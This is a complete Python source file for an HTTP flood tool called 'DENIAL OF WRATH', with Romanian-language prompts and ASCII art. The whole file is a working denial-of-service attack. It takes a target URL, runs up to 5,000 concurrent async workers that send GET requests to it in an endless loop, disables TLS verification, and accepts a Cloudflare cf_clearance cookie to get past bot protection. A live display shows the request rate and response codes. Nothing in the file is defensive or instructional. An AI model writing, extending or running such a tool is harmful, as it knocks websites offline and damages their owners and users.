import asyncio
import aiohttp
import os
import sys
import time
from yarl import URL
from collections import Counter

os.system('color 0F' if os.name == 'nt' else '')

ASCII_ART = r"""
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣾⣿⣷⡖⣶⣶⣦⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⢹⣿⡿⠷⠛⠉⠁⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⢸⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⢸⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⢸⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⢸⣿⣇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢨⣾⣿⣿⣷⣦⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⠘⣿⠀⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠠⢘⣿⠀⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢈⡆⣿⡁⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣤⣿⣿⣧⣿⣿⣄⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⣿⣿⡗⣻⣿⡇⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⡇⢽⣿⡇⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣷⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⡇⢸⣿⣿⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣧⣼⣿⣿⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣿⣿⣿⣿⣿⣿⣥⡄⠀⠀⠀⠀⠀⠀
⠀⠀⠀⣀⣤⣾⣦⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀
⠠⣴⣾⣿⣿⣿⣿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠹⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀
⠀⠈⢿⣿⣿⣿⣿⣿⣿⣷⣤⡀⠀⠀⠀⠀⠀⠀⢰⣿⣿⣿⣿⣿⣿⡿⣷⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠹⢿⣿⣿⣿⣿⣿⣿⣿⣷⣦⣄⣀⠀⠀⢸⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠙⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⢰⣶⣶⣶⠂⠀
⠀⠀⠀⠀⠀⠀⠀⠉⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣇⣀⣼⣿⣿⣿⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠛⠿⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠸⣿⣿⡿⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣀⣦⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣿⣿⣟⡃⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⡼⠛⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⠉⣿⣿⣿⣥⡄
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣇⠀⠀⢺⣿⣿⣿⣿⣿⣿⣿⣿⠀⣿⣿⡿⠿⠇
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠨⡏⠓⢾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣾⣿⣗⠇⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣸⣿⣷⣿⣿⣿⣿⣿⣿⣿⣿⣿⠹⣿⣿⣿⠇⠀
⠀⠀⠀⠀⠀⠀⠀⠀⣀⣀⣠⣤⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠻⢸⣿⣿⣿⠁⠀
⠀⠀⠀⠀⠀⠀⠀⠰⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠃⠀⢸⣿⣿⣿⡆⠀
⠀⠀⠀⠀⠀⠀⠀⠀⢻⣿⡿⠿⠟⠋⠉⠁⠀⠉⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⣿⣿⣿⣿⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⣿⣿⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⡧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⣿⣿⣿⣿⣿⣿⣿⣿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠉⠙⠛⠛⠛⠿⠿⠿⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀"""

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def show_help():
    print("\nCOMENZI DISPONIBILE:")
    print("seturl:(url)")
    print("agentdeutilizator:default")
    print("puteredelucratori:(number)")
    print("cf_clearence:(token here)")
    print("start - start attack")
    print("help - shows this message")
    print("exit - terminate process")

def get_config():
    clear_screen()
    print(ASCII_ART)
    print("\n" + "="*75)
    print("    ᡕᠵ╦ᡁ═━╾  DENIAL OF WRATH .")
    print("="*75)
    
    config = {
        'target': '',
        'cf_val': '',
        'ua': 'MoXilla/D999.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like YouAreGettingDOSED) Chrome/122.0.0.0 Safari/537.36',
        'concurrency': 200
    }
    
    show_help()
    
    while True:
        cmd = input("\n> ").strip().lower()
        
        if cmd.startswith('seturl:'):
            url = cmd[7:].strip()
            if url:
                config['target'] = url
                print(f"[.] URL Acquired: {config['target']}")
            else:
                print("[.] URL Negative")
                
        elif cmd.startswith('agentdeutilizator:'):
            agent = cmd[18:].strip()
            if agent == 'default':
                print("[+] User-Agent setat la default")
            else:
                config['ua'] = agent
                print(f"[.] User-Agent Acquired: {config['ua']}")
                
        elif cmd.startswith('puteredelucratori:'):
            try:
                num = int(cmd[18:].strip())
                if num > 0 and num <= 5000:
                    config['concurrency'] = num
                    print(f"[+] Putere setata la: {config['concurrency']} workers")
                else:
                    print("[-] Number Negative (1-5000)")
            except:
                print("[.] Number Negative")
                
        elif cmd.startswith('cf_clearence:'):
            token = cmd[13:].strip()
            config['cf_val'] = token
            print(f"[.] cf_clearance Acquired: {token[:20]}..." if token else "[-] Token gol")
            
        elif cmd == 'start':
            if not config['target']:
                print("[.] Acquire A Url First")
                continue
            return config['target'], config['cf_val'], config['ua'], config['concurrency']
            
        elif cmd == 'help':
            show_help()
            
        elif cmd == 'exit':
            print("[.] Terminating Process...")
            sys.exit(0)
        else:
            print("[.] Unknown.")

class BrutalEngine:
    def __init__(self, target, cf_val, ua, concurrency):
        self.target = target
        self.concurrency = concurrency
        self.cf_val = cf_val
        self.ua = ua
        self.status_codes = Counter()
        self.total_sent = 0
        self.exceptions = 0
        self.start_time = None

    async def attack_unit(self, session):
        while True:
            try:
                async with session.get(self.target, timeout=10, ssl=False) as response:
                    self.status_codes[response.status] += 1
                    self.total_sent += 1
                    await response.release()
            except Exception:
                self.exceptions += 1
                self.total_sent += 1

    async def monitor(self):
        while True:
            await asyncio.sleep(1)
            if self.start_time:
                elapsed = time.time() - self.start_time
                rps = self.total_sent / elapsed if elapsed > 0 else 0
                status_line = " | ".join([f"[{code}]: {count}" for code, count in sorted(self.status_codes.items())])
                clear_screen()
                print(ASCII_ART)
                print("="*75)
                print(f" TARGET: {self.target}")
                print(f" WORKERS: {self.concurrency} | ELAPSED: {int(elapsed)}s | RPS: {int(rps)}")
                print("="*75)
                print(f"\n STATUS LOGS:")
                print(f" {status_line if status_line else '[Asteptare raspunsuri...]'}")
                print(f" [ERORI RETELE/TIMEOUT]: {self.exceptions}")
                print("\n" + "="*75)
                print(" Apasa CTRL+C pentru a opri atacul.")

    async def run(self):
        self.start_time = time.time()
        jar = aiohttp.CookieJar(unsafe=True)
        if self.cf_val:
            target_url = URL(self.target)
            jar.update_cookies({"cf_clearance": self.cf_val}, target_url)
        headers = {
            "User-Agent": self.ua,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1",
            "Cache-Control": "no-cache"
        }
        connector = aiohttp.TCPConnector(
            limit=0, 
            limit_per_host=self.concurrency,
            force_close=False, 
            enable_cleanup_closed=True,
            ssl=False
        )
        async with aiohttp.ClientSession(
            connector=connector, 
            headers=headers,
            cookie_jar=jar
        ) as session:
            asyncio.create_task(self.monitor())
            workers = [asyncio.create_task(self.attack_unit(session)) for _ in range(self.concurrency)]
            await asyncio.gather(*workers)

if __name__ == "__main__":
    try:
        target, cf_val, ua, concurrency = get_config()
        engine = BrutalEngine(target, cf_val, ua, concurrency)
        asyncio.run(engine.run())
    except KeyboardInterrupt:
        print(f"\n\n[!] Atac oprit. Total cereri: {engine.total_sent}")
        sys.exit(0)
    except Exception as e:
        print(f"\n[!] Eroare: {e}")
